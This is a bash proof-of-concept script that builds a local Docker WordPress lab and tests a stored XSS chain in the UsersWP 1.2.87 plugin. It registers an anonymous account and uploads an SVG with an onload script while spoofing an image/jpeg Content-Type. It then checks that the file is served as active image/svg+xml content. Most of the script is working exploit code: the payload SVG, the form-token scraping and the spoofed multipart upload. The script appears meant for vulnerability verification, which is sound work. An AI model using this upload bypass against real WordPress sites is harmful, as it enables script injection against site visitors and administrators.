#!/usr/bin/env bash
# L3 lab: UsersWP 1.2.87 registration file field -> SVG stored and served as active content (stored XSS).
#
# Usage:  bash run-uwp-svg.sh [/path/to/userswp.1.2.87.zip]
#   With no argument, the plugin is downloaded from WordPress.org into .cache/.
#
# Starts its own Docker stack on 127.0.0.1:7011 (WordPress 6.7 / PHP 8.2, MySQL 8.0), makes HTTP
# requests as an anonymous visitor, prints a verdict, and leaves the stack up.
# Re-running removes its own stack first.
#
# Chain under test (UsersWP 1.2.87):
#   registration file field (image-only list) -> client-declared Content-Type accepted
#   -> file stored with its .svg extension -> served as image/svg+xml with no restrictive headers.
# The image-only field and the SVG-enabling mu-plugin are lab shortcuts (steps 4-5).
#
# Exit codes: 0 = confirmed, 1 = not confirmed, 2 = a control failed (result not trustworthy).
set -euo pipefail

DIR="$(cd "$(dirname "$0")" && pwd)"
WORK="$DIR/work"
CACHE="$DIR/.cache"
SITE="http://127.0.0.1:7011"
PLUGIN_VERSION="1.2.87"
PLUGIN_ZIP_URL="https://downloads.wordpress.org/plugin/userswp.${PLUGIN_VERSION}.zip"
PLUGIN_ZIP_SHA256="${PLUGIN_ZIP_SHA256:-}"   # paste the sha256 printed by your first run to pin it
WP_IMAGE="${WP_IMAGE:-wordpress:6.7-php8.2-apache}"
DB_IMAGE="${DB_IMAGE:-mysql:8.0.40}"
ADMIN_PASS='AdminPass!2026'
REG_PASS='PocPass!2026'
TAG="$RANDOM$RANDOM"
export COMPOSE_PROJECT_NAME=uwp-lab
COMPOSE=(docker compose -p uwp-lab -f "$WORK/docker-compose.yml")

# 1x1 PNG, used only as the honest control upload
CONTROL_PNG_B64='iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=='

wpcli() { "${COMPOSE[@]}" exec -T wordpress wp "$@" --path=/var/www/html --allow-root </dev/null; }
# wpval: run wp, drop stderr (PHP notices), keep the last stdout line as the value
wpval() {
  # Avoid pipefail: a no-match grep must not turn into a fatal pipeline for the caller.
  # Temporary authorisation: this lab container runs WP-CLI as root.
  local out
  out="$(wpcli "$@" 2>/dev/null || true)"
  out="$(printf '%s\n' "$out" | grep -v '^[[:space:]]*$' | tail -n1 | tr -d '\r' || true)"
  printf '%s' "$out"
}

echo "==> 0. Plugin source (untrusted: unzip only, nothing is executed from the archive)"
if [ -f "$WORK/docker-compose.yml" ]; then
  docker compose -p uwp-lab -f "$WORK/docker-compose.yml" down -v >/dev/null 2>&1 || true
fi
ZIP="${1:-}"
if [ -z "$ZIP" ]; then
  mkdir -p "$CACHE"
  ZIP="$CACHE/userswp.$PLUGIN_VERSION.zip"
  if [ ! -f "$ZIP" ]; then
    echo "    downloading $PLUGIN_ZIP_URL"
    if ! curl -fsSL -o "$ZIP.part" "$PLUGIN_ZIP_URL"; then
      rm -f "$ZIP.part"; echo "download failed. Pass a local zip as the first argument."; exit 1
    fi
    mv "$ZIP.part" "$ZIP"
  fi
fi
[ -f "$ZIP" ] || { echo "zip not found: $ZIP"; exit 1; }
SHA="$(sha256sum "$ZIP" | cut -d' ' -f1)"
echo "    sha256 $SHA"
if [ -n "$PLUGIN_ZIP_SHA256" ] && [ "$SHA" != "$PLUGIN_ZIP_SHA256" ]; then
  echo "checksum mismatch (expected $PLUGIN_ZIP_SHA256)"; exit 1
fi
rm -rf "$WORK"; mkdir -p "$WORK/unzip"
unzip -q "$ZIP" -d "$WORK/unzip"
SRC="$WORK/unzip/userswp"
[ -f "$SRC/userswp.php" ] || { echo "userswp.php not found in the archive"; exit 1; }
HDR_VER="$(grep -m1 '^Version:' "$SRC/userswp.php" | sed 's/^Version:[[:space:]]*//' | tr -d '\r' || true)"
[ "$HDR_VER" = "$PLUGIN_VERSION" ] || { echo "version header is '$HDR_VER', expected $PLUGIN_VERSION"; exit 1; }

cat > "$WORK/docker-compose.yml" <<YAML
services:
  db:
    image: ${DB_IMAGE}
    environment: {MYSQL_ROOT_PASSWORD: root, MYSQL_DATABASE: wordpress, MYSQL_USER: wp, MYSQL_PASSWORD: wp}
    volumes: ["db:/var/lib/mysql"]
  wordpress:
    image: ${WP_IMAGE}
    depends_on: [db]
    ports: ["127.0.0.1:7011:80"]
    environment: {WORDPRESS_DB_HOST: db, WORDPRESS_DB_USER: wp, WORDPRESS_DB_PASSWORD: wp, WORDPRESS_DB_NAME: wordpress}
volumes:
  db:
YAML

# Payload: the SVG the attacker uploads
cat > "$WORK/poc.svg" <<'SVG'
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"><text>UWP_SVG_XSS</text></svg>
SVG

echo "==> 1. Start the stack"
for cid in $(docker ps -aq --filter publish=7011); do
  case "$(docker inspect -f '{{.Config.Image}}' "$cid")" in
    wordpress:*) docker rm -f "$cid" >/dev/null ;;
    *) echo "port 7011 is used by another container ($cid). Stop it, then rerun."; exit 1 ;;
  esac
done
"${COMPOSE[@]}" up -d
for _ in $(seq 90); do
  "${COMPOSE[@]}" exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1 && break
  sleep 2
done
"${COMPOSE[@]}" exec -T db mysqladmin ping -h localhost -uwp -pwp --silent >/dev/null 2>&1 \
  || { echo "MySQL not ready. Check: docker compose -p uwp-lab -f $WORK/docker-compose.yml logs db"; exit 1; }
for _ in $(seq 60); do
  body="$(curl -s "$SITE/wp-admin/install.php" || true)"
  if [ -n "$body" ] && ! grep -q 'Error establishing a database connection' <<<"$body"; then break; fi
  sleep 2
done
if grep -q 'Error establishing a database connection' <<<"$body"; then
  echo "WordPress cannot reach the database. Check: docker compose -p uwp-lab -f $WORK/docker-compose.yml logs wordpress"
  exit 1
fi
"${COMPOSE[@]}" exec -T wordpress bash -c 'curl -sfLo /usr/local/bin/wp https://raw.githubusercontent.com/wp-cli/builds/gh-pages/phar/wp-cli.phar && chmod +x /usr/local/bin/wp' </dev/null

echo "==> 2. WordPress, UsersWP $PLUGIN_VERSION, stock theme"
for i in 1 2 3 4 5; do
  if wpcli core install --url="$SITE" --title="UWP Lab" --admin_user=admin --admin_password="$ADMIN_PASS" \
    --admin_email=admin@lab.test --skip-email >/dev/null 2>&1; then
    break
  fi
  if [ "$i" -eq 5 ]; then
    echo "core install failed" >&2
    wpcli core install --url="$SITE" --title="UWP Lab" --admin_user=admin --admin_password="$ADMIN_PASS" \
      --admin_email=admin@lab.test --skip-email 2>&1 | tail -8 >&2
    exit 1
  fi
  sleep 5
done
"${COMPOSE[@]}" cp "$SRC" wordpress:/var/www/html/wp-content/plugins/userswp
"${COMPOSE[@]}" exec -T wordpress chown -R www-data:www-data /var/www/html/wp-content/plugins/userswp </dev/null
wpcli plugin activate userswp >/dev/null 2>&1 || true
# Use the core "get" path directly, not a pipe: this is a single line and avoids
# pipeline status leakage from empty/failed WP-CLI output.
for _ in 1 2 3 4 5; do
  wpcli plugin get userswp --field=version > "$WORK/active-version.txt" 2>"$WORK/active-version.err" || true
  ACTIVE_VER="$(tr -d '\r\n' < "$WORK/active-version.txt")"
  [ -n "$ACTIVE_VER" ] && break
  sleep 2
done
echo "    plugin version reported: ${ACTIVE_VER:-<none>}"
if [ "$ACTIVE_VER" != "$PLUGIN_VERSION" ]; then
  echo "wrong plugin version active (got '${ACTIVE_VER:-<empty>}')" >&2
  wpcli plugin get userswp --field=version 2>&1 | tail -8 >&2
  exit 1
fi
# The stock theme avoids a theme-specific empty page on the registration route (seen in lab testing)
wpcli theme activate twentytwentyfive >/dev/null 2>&1
echo "    active theme: $(wpval theme list --status=active --field=name)"
wpcli option update users_can_register 1 >/dev/null 2>&1
REG_ID="$(wpval eval '$s = get_option("uwp_settings"); echo (int) ($s["register_page"] ?? 0);')"
[[ "$REG_ID" =~ ^[0-9]+$ ]] && [ "$REG_ID" != "0" ] || { echo "could not read the UsersWP registration page ID (got '$REG_ID')"; exit 1; }
echo "    registration page ID: $REG_ID"

PAGE_BYTES="$(curl -s -o /dev/null -w '%{size_download}' "$SITE/?page_id=$REG_ID")"
[ "$PAGE_BYTES" -gt 0 ] || { echo "registration page is empty ($PAGE_BYTES bytes). Check the theme and plugins."; exit 1; }
echo "    registration page size: $PAGE_BYTES bytes"

echo "==> 3. Control: stock WordPress does not allow SVG uploads (before the lab shortcut)"
SVG_BEFORE="$(wpval eval 'echo in_array("image/svg+xml", get_allowed_mime_types(), true) ? "yes" : "no";')"
echo "    SVG allowed by WordPress: $SVG_BEFORE (expected: no)"

echo "==> 4. Lab shortcut: add an image-only registration file field"
cat > "$WORK/lab-field.php" <<'PHP'
<?php
global $wpdb;
$fields = $wpdb->prefix . 'uwp_form_fields';
$extras = $wpdb->prefix . 'uwp_form_extras';
$meta   = $wpdb->prefix . 'uwp_usermeta';
if (! $wpdb->get_var("SELECT id FROM $fields WHERE htmlvar_name='pocimage'")) {
    $extra = serialize(array('uwp_file_types' => array('jpg', 'jpeg', 'png', 'gif')));
    $wpdb->insert($fields, array(
        'form_type' => 'account', 'data_type' => 'TEXT', 'field_type' => 'file',
        'field_type_key' => 'file', 'site_title' => 'POC Image', 'form_label' => 'POC Image',
        'htmlvar_name' => 'pocimage', 'sort_order' => 100, 'is_active' => '1',
        'is_public' => '1', 'is_required' => '0', 'is_register_field' => '1',
        'form_id' => 1, 'extra_fields' => $extra,
    ));
}
if (! $wpdb->get_var("SELECT id FROM $extras WHERE form_type='register' AND site_htmlvar_name='pocimage'")) {
    $wpdb->insert($extras, array(
        'form_type' => 'register', 'field_type' => 'file', 'site_htmlvar_name' => 'pocimage',
        'sort_order' => 100, 'is_default' => '0', 'form_id' => 1,
    ));
}
if (! $wpdb->get_var("SHOW COLUMNS FROM `$meta` LIKE 'pocimage'")) {
    $wpdb->query("ALTER TABLE `$meta` ADD COLUMN `pocimage` varchar(255) NULL");
}
echo "field ok\n";
PHP
"${COMPOSE[@]}" cp "$WORK/lab-field.php" wordpress:/tmp/lab-field.php
FIELD_OUT="$(wpcli eval-file /tmp/lab-field.php 2>/dev/null | tail -n1 | tr -d '\r')"
[ "$FIELD_OUT" = "field ok" ] || { echo "lab field was not created (got '$FIELD_OUT')"; exit 1; }

echo "==> 5. Lab shortcut: enable SVG uploads with a mu-plugin"
cat > "$WORK/uwp-poc-svg.php" <<'PHP'
<?php
// Simulates a site that allows SVG uploads (common with an SVG support plugin).
add_filter('upload_mimes', function ($mimes) {
    $mimes['svg'] = 'image/svg+xml';
    return $mimes;
});
PHP
"${COMPOSE[@]}" exec -T wordpress mkdir -p /var/www/html/wp-content/mu-plugins </dev/null
"${COMPOSE[@]}" cp "$WORK/uwp-poc-svg.php" wordpress:/var/www/html/wp-content/mu-plugins/uwp-poc-svg.php
"${COMPOSE[@]}" exec -T wordpress chown -R www-data:www-data /var/www/html/wp-content/mu-plugins /var/www/html/wp-content/uploads </dev/null
SVG_AFTER="$(wpval eval 'echo in_array("image/svg+xml", get_allowed_mime_types(), true) ? "yes" : "no";')"
echo "    SVG allowed after shortcut: $SVG_AFTER (expected: yes)"

# register USER FILE MIME FILENAME -> prints the HTTP status on stdout.
# Errors go to stderr so $(...) capture never hides them.
register() {
  local user="$1" file="$2" mime="$3" name="$4" nonce hash page
  page="$WORK/reg-page-$user.html"
  if ! curl -fsS -o "$page" "$SITE/?page_id=$REG_ID"; then
    echo "    could not fetch the registration page $REG_ID" >&2; return 1
  fi
  nonce="$(grep -o 'name="uwp_register_nonce" value="[^"]*"' "$page" | head -1 | sed 's/.*value="//;s/"//' || true)"
  hash="$(grep -o 'name="uwp_register_hash" value="[^"]*"' "$page" | head -1 | sed 's/.*value="//;s/"//' || true)"
  if [ -z "$nonce" ] || [ -z "$hash" ]; then
    echo "    form tokens not found in $page ($(wc -c < "$page") bytes)" >&2; return 1
  fi
  curl -s -o "$WORK/reg-resp-$user.html" -w '%{http_code}' -X POST "$SITE/?page_id=$REG_ID" \
    -F "username=$user" -F "email=$user@lab.test" \
    -F "password=$REG_PASS" -F "confirm_password=$REG_PASS" \
    -F 'first_name=Poc' -F 'last_name=Lab' \
    -F "uwp_register_nonce=$nonce" -F "uwp_register_hash=$hash" \
    -F 'uwp_register_form_id=1' -F 'uwp_register_hp=' -F "redirect_to=$SITE" \
    -F 'uwp_register_submit=Register' \
    -F "pocimage=@$file;type=$mime;filename=$name"
}

# stored_url LOGIN -> prints the stored file URL, or nothing
stored_url() {
  wpval eval "\$u = get_user_by('login', '$1'); echo \$u ? (string) uwp_get_usermeta(\$u->ID, 'pocimage') : '';"
}

echo "==> 6. Control: an honest PNG upload is stored and served as image/png"
printf '%s' "$CONTROL_PNG_B64" | base64 -d > "$WORK/control.png"
CTRL_USER="pocctl$TAG"
if ! CTRL_HTTP="$(register "$CTRL_USER" "$WORK/control.png" image/png control.png)"; then
  echo "CONTROL FAILED: the registration request could not be sent (see the message above)."; exit 2
fi
CTRL_URL="$(stored_url "$CTRL_USER")"
echo "    HTTP $CTRL_HTTP, stored: ${CTRL_URL:-none}"
if [ -z "$CTRL_URL" ]; then
  echo "CONTROL FAILED: the registration upload form does not store a valid image. Result not trustworthy."
  exit 2
fi

echo "==> 7. Attack: SVG sent with a spoofed image/jpeg Content-Type"
SVG_USER="pocsvg$TAG"
if ! ATK_HTTP="$(register "$SVG_USER" "$WORK/poc.svg" image/jpeg poc.svg)"; then
  echo "NOT CONFIRMED: the attack registration request could not be sent (see the message above)."; exit 1
fi
SVG_URL="$(stored_url "$SVG_USER")"
echo "    HTTP $ATK_HTTP, stored: ${SVG_URL:-none}"
if [ -z "$SVG_URL" ]; then
  echo "NOT CONFIRMED: the spoofed SVG was not stored. See $WORK/reg-resp-$SVG_USER.html"
  exit 1
fi

echo "==> 8. Fetch the stored file as an anonymous visitor"
curl -s -D "$WORK/svg-headers.txt" -o "$WORK/svg-fetched.svg" "$SVG_URL"
SERVED_CT="$(grep -i '^content-type:' "$WORK/svg-headers.txt" | tr -d '\r' | head -1 || true)"
HAS_CSP="$(grep -ci '^content-security-policy:' "$WORK/svg-headers.txt" || true)"
HAS_DISP="$(grep -ci '^content-disposition:' "$WORK/svg-headers.txt" || true)"
echo "    $SERVED_CT"
echo "    Content-Security-Policy headers: $HAS_CSP   Content-Disposition headers: $HAS_DISP"

echo "==> 9. Verdict"
PAYLOAD_OK=no; grep -q 'onload="alert(document.domain)"' "$WORK/svg-fetched.svg" && PAYLOAD_OK=yes
if [[ "$SVG_URL" == *.svg ]] && grep -qi '^content-type: image/svg+xml' "$WORK/svg-headers.txt" && [ "$PAYLOAD_OK" = yes ]; then
  echo "CONFIRMED: an anonymous visitor uploaded SVG through the registration form (stored as $SVG_URL)."
  echo "The file is served as image/svg+xml with its script intact. Open $SVG_URL in a browser to see whether the alert runs."
  echo "Browser execution was not automated; the header and payload checks are the evidence recorded here."
  exit 0
fi
echo "NOT CONFIRMED: stored file type, name or payload did not match. Check $WORK/svg-headers.txt and $WORK/svg-fetched.svg."
exit 1